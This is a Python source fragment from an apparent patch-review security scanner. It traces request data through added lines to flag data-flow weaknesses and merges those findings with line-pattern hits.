    if fp.binary or fp.patch_missing or fp.status == "removed" or is_test_path(fp.path):
        return []
    if not any(_applies(p, fp.path) for p in ALL_FLOW_FILES):
        return []
    added = fp.added_lines
    if not added:
        return []
    if full_text is not None:
        lines = list(enumerate(full_text.splitlines(), 1))
    else:
        lines = [(ln.new_no, ln.text) for h in fp.hunks for ln in h.lines if ln.kind != "-" and ln.new_no]
    out: list[Hit] = []
    seen: set[tuple[str, int]] = set()
    try:
        found = analyze(fp.path, lines)
    except Exception:  # noqa: BLE001  # a parsing surprise must never stop the review
        return []
    for h in found:
        if h.line not in added or (h.kind, h.line) in seen:
            continue
        if h.kind.startswith("clear:"):
            kinds = KINDS if h.kind == "clear:*" else [h.kind[6:]]
            out.extend(Hit(CLEAR_RULES[k], fp.path, h.line, "") for k in kinds)
            continue
        seen.add((h.kind, h.line))
        note = "Request data reaches here directly." if h.origin == h.line else f"Request data reaches here from line {h.origin}."
        out.append(Hit(FLOW_RULES[h.kind], fp.path, h.line, h.text, note=note))
    return out


def _applies(pattern: str, path: str) -> bool:
    from ..filters import glob_match

    name = path.rsplit("/", 1)[-1]
    return glob_match(pattern, name)


def merge(line_hits: list[Hit], flow_hits: list[Hit]) -> list[Hit]:
    """Keep one finding per weakness per line: a flow hit replaces the pattern hit it explains."""
    if not flow_hits:
        return line_hits
    replaced, cleared = set(), set()
    for h in flow_hits:
        for k in KINDS:
            if h.rule.id == FLOW_RULES[k].id:
                replaced.update((h.path, h.line, rid) for rid in SAME_WEAKNESS.get(k, ()))
            elif h.rule.id == CLEAR_RULES[k].id:
                cleared.update((h.path, h.line, rid) for rid in SAME_WEAKNESS.get(k, ()))
    kept = [
        h for h in line_hits
        if (h.path, h.line, h.rule.id) not in replaced
        and ((h.path, h.line, h.rule.id) not in cleared or h.rule.confidence == "high")
    ]
    return kept + [h for h in flow_hits if not h.rule.id.startswith("flow-clear-")]


__all__ = ["FLOW_RULES", "analyze", "merge", "scan_patch_flow"]
